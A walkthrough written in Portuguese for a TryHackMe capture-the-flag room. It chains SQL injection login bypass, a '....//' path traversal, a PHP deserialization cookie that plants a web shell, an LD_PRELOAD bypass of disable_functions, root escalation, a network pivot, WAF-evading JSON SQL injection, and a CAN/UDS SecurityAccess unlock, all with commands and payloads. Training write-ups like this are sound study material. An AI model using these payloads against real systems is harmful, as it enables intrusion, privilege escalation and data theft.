# Side Quest 9 - Dashing Through the CAN-mas

Guia da [Side Quest 9: Dashing Through the CAN-mas](https://tryhackme.com/room/sq9-dashing-through-the-canmas-gffgrw), do Advent of Cyber 2026. A sequência passa pelo PeakBoard, pelo Fleet Registry e por um gateway de diagnóstico no barramento CAN. As três etapas abaixo foram reproduzidas na Lab Machine da sala. Use uma Kali local conectada à VPN do TryHackMe; inicie somente a Lab Machine e substitua o IP pelo da sua instância. Não é necessário iniciar a AttackBox.

```bash
export TARGET='IP_DA_LAB_MACHINE'
```

## Primeira flag: cookie legado do PeakBoard

O portal em `http://${TARGET}/` usa PHP e SQLite. No login, o campo `username` aceita a sequência `admin'-- -`, que comenta a verificação da senha e cria uma sessão administrativa. Confirme o redirecionamento a `/dashboard.php` e o cookie `PHPSESSID` antes de analisar o segundo mecanismo de sessão.

Antes de gerar o cookie, obtenha `APP_SECRET` pela função de download em `/documents.php`. Ela remove a sequência `../` do parâmetro `download` somente uma vez. Ao receber `....//includes/config.php`, a remoção deixa `../includes/config.php`, e `readfile` devolve o código PHP como texto. Use a sessão administrativa criada no login: a resposta deve começar com `<?php` e conter a definição de `APP_SECRET`. O script abaixo faz essa leitura e extrai o valor automaticamente, sem imprimi-lo nem armazená-lo no guia. Uma tentativa direta com `../includes/config.php` foi rejeitada; a sequência sobreposta foi confirmada na nova Lab Machine.

O login **não precisa emitir** um cookie `pb_prefs` para a falha existir. O código de autenticação também processa esse cookie quando o cliente o envia: ele decodifica Base64, separa um HMAC-SHA256 dos bytes compactados, descompacta e chama `unserialize`. A verificação posterior exige apenas que o valor principal seja um array; objetos dentro dele ainda são construídos. Um `BatchProcessor` com `pending` não vazio chama `process` do seu `handler` no destrutor. Se o handler for `CacheWarmer`, o método grava `pending` em `storePath/entryKey`.

`APP_SECRET` é a parte fixa da assinatura. O script [sq9_cookie_shell.py](scripts/sq9_cookie_shell.py) obtém essa parte pelo download vulnerável, testa os 256 valores possíveis de `RUNTIME_KEY`, assina um array que contém os dois objetos e verifica se o arquivo PHP temporário foi criado. Ele confirma a execução com o marcador `SQ9_EXEC_OK`:

```bash
python3 scripts/sq9_cookie_shell.py "$TARGET"
```

O arquivo criado é `/pb_exec.php`. Ele aceita um trecho PHP codificado em Base64 no campo `c`. Use [sq9_php_exec.py](scripts/sq9_php_exec.py) para examinar a configuração dessa instância. As funções de execução direta estão desativadas, e `open_basedir` restringe a leitura feita pelo PHP; por isso, não tente ler `/entrypoint.sh` com `file_get_contents`:

```bash
printf "echo ini_get('disable_functions'), PHP_EOL, ini_get('open_basedir');\n" > sq9_php_config.php
python3 scripts/sq9_php_exec.py "$TARGET" sq9_php_config.php
```

`mail()` e `putenv()` continuam disponíveis. O constructor em [sq9_ldexec.c](scripts/sq9_ldexec.c) executa um comando quando uma biblioteca é carregada por `LD_PRELOAD`. [sq9_ldexec.py](scripts/sq9_ldexec.py) transfere a biblioteca temporariamente pelo helper PHP, aciona `mail()` e devolve a saída. Esse processo de shell permite ler o entrypoint fora de `open_basedir`, encontrar a senha de root da instância e executar o binário SUID `/readflag`:

```bash
gcc -shared -fPIC -o sq9_ldexec.so scripts/sq9_ldexec.c
printf 'id\n' > sq9_cmd.txt
python3 scripts/sq9_ldexec.py "$TARGET" sq9_ldexec.so sq9_cmd.txt
printf 'cat /entrypoint.sh\n' > sq9_cmd.txt
python3 scripts/sq9_ldexec.py "$TARGET" sq9_ldexec.so sq9_cmd.txt
printf '/readflag\n' > sq9_cmd.txt
python3 scripts/sq9_ldexec.py "$TARGET" sq9_ldexec.so sq9_cmd.txt
```

Confirme o usuário retornado por `id` e guarde a senha do entrypoint apenas durante a execução do laboratório. `/readflag` é um binário SUID da instância que imprime a primeira flag; `/flag.txt` contém o mesmo valor. O helper e os arquivos temporários desaparecem quando a Lab Machine reinicia, então repita a criação do cookie se renovar a instância.

## Segunda flag: Fleet Registry e JSON no diagnóstico

O Fleet Registry fica em `10.10.10.2:8080`, na rede interna da primeira máquina. A Kali não alcança esse endereço diretamente. O binário `pb-fleet-syncd` da primeira máquina faz uma chamada de saúde ao Fleet com o usuário `svc_waf`; o corpo desse pedido e a senha definida no `/entrypoint.sh` permitiram autenticar uma sessão no serviço. A página do Fleet aponta para `/api/diagnostics`.

O parâmetro `service` do diagnóstico é usado numa consulta SQLite. Na reprodução, `GET /api/diagnostics?service=' OR 1=1-- -` e o mesmo valor em formulário `POST` retornaram `403 WAF_DENY`. Enviar o filtro em JSON por `POST /api/diagnostics` chegou ao handler: `"service":"' OR 1=1-- -"` retornou os quatro serviços. A diferença está na inspeção do corpo pelo WAF, não em uma autorização nova.

Um `UNION SELECT 1,2,3,4,5,6` confirmou que a resposta tem seis colunas e que a segunda aparece como `service_name`. Em seguida, `UNION SELECT 0,name,sql,0,0,0 FROM sqlite_master WHERE type='table'-- -` revelou o esquema de `waf_bypass_flags (id,flag,note)`. Só então consulte essa tabela, sem inserir a resposta completa no guia:

```text
POST /api/diagnostics HTTP/1.1
Content-Type: application/json
Cookie: <SESSÃO_FLEET>

{"service":"' UNION SELECT 0,flag,note,0,0,0 FROM waf_bypass_flags-- -"}
```

O script [sq9_fleet_registry.py](scripts/sq9_fleet_registry.py) usa o helper PHP da primeira etapa como ponte TCP. Ele pede a senha do Fleet no terminal, faz o login de `svc_waf` e envia apenas a consulta necessária ao diagnóstico. Não contém senha nem flag:

```bash
python3 scripts/sq9_fleet_registry.py --box1 "http://${TARGET}/pb_exec.php"
```

Confirme que a resposta do serviço retornou a flag no campo `service_name`. Se o login falhar, releia a senha da **instância atual**; a renovação da Lab Machine remove o helper e exige refazer a primeira etapa.

## Terceira flag: SecurityAccess no gateway CAN

A primeira máquina pode alcançar a rede `10.10.10.0/24`, e o Fleet Registry roteia para a rede automotiva `10.10.20.0/24`. Para chegar ao serviço CAN, entre como root na primeira máquina com a senha encontrada no entrypoint e adicione a rota temporária. O comando abaixo usa o mesmo `sq9_ldexec.py` da primeira etapa; substitua o marcador pela senha da **sua** instância e apague o arquivo local após confirmar a rota:

```bash
cat > sq9_route_cmd.txt <<'EOF'
printf '%s\n' 'SENHA_DO_ENTRYPOINT' | su root -c 'ip route replace 10.10.20.0/24 via 10.10.10.2 && ip route show 10.10.20.0/24'
EOF
python3 scripts/sq9_ldexec.py "$TARGET" sq9_ldexec.so sq9_route_cmd.txt
rm sq9_route_cmd.txt
```

O serviço em `10.10.20.3:29536` transporta quadros CAN de 12 bytes: ID de arbitragem de quatro bytes em ordem de rede e oito bytes de dados. As mensagens maiores usam ISO-TP. A ECU de diagnóstico recebe no ID `0x7e7` e responde no `0x7ef`.

Abra a sessão UDS estendida com `10 03`. SecurityAccess usa dois níveis: peça os seeds com `27 01` e `27 03` e responda com `27 02` e `27 04`. Em cada resposta, a chave são quatro bytes big-endian de `crc32(seed)`. Confirme `67 02` e `67 04` antes de ler a memória com o serviço `0x23` (ReadMemoryByAddress).

[sq9_can_gateway.py](scripts/sq9_can_gateway.py) implementa essa troca, o controle de fluxo ISO-TP e uma leitura em janelas pequenas. Ele procura o padrão de flag apenas na resposta da Lab Machine; não traz um valor pronto:

```bash
python3 scripts/sq9_can_gateway.py \
  --box1 "http://${TARGET}" \
  --gateway 10.10.20.3 --port 29536 \
  --start 0x0000 --end 0x3000 --step 0x20
```

Verifique as mensagens `UNLOCKED level=1`, `UNLOCKED level=3` e a linha `FOUND`. Se houver `CONNECT_ERROR`, confira a rota e a permanência da primeira máquina; se houver `UNLOCK_FAILED`, abra nova conexão antes de tentar de novo.

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | What is the first flag? | `THM{ch4...}` |
| 1 | 2 | What is the second flag? | `THM{c0n...}` |
| 1 | 3 | What is the third flag? | `THM{d14...}` |

## Arquivos auxiliares

- [sq9_cookie_shell.py](scripts/sq9_cookie_shell.py) - estabelece a sessão, lê `APP_SECRET` pelo download vulnerável, testa o nonce e instala o helper PHP temporário.
- [sq9_php_exec.py](scripts/sq9_php_exec.py) - envia um trecho PHP local ao helper.
- [sq9_ldexec.c](scripts/sq9_ldexec.c) - executa um comando ao carregar a biblioteca pelo constructor.
- [sq9_ldexec.py](scripts/sq9_ldexec.py) - transfere a biblioteca e captura a saída do comando.
- [sq9_fleet_registry.py](scripts/sq9_fleet_registry.py) - autentica no Fleet e consulta a tabela da segunda prova sem credenciais embutidas.
- [sq9_can_gateway.py](scripts/sq9_can_gateway.py) - negocia SecurityAccess e lê a memória do gateway.

Ao terminar, apague os arquivos locais que contenham senha, remova a rota temporária se a Lab Machine continuar ativa e encerre a Lab Machine pela sala.

[Voltar às Side Quests de 2026](README.md)
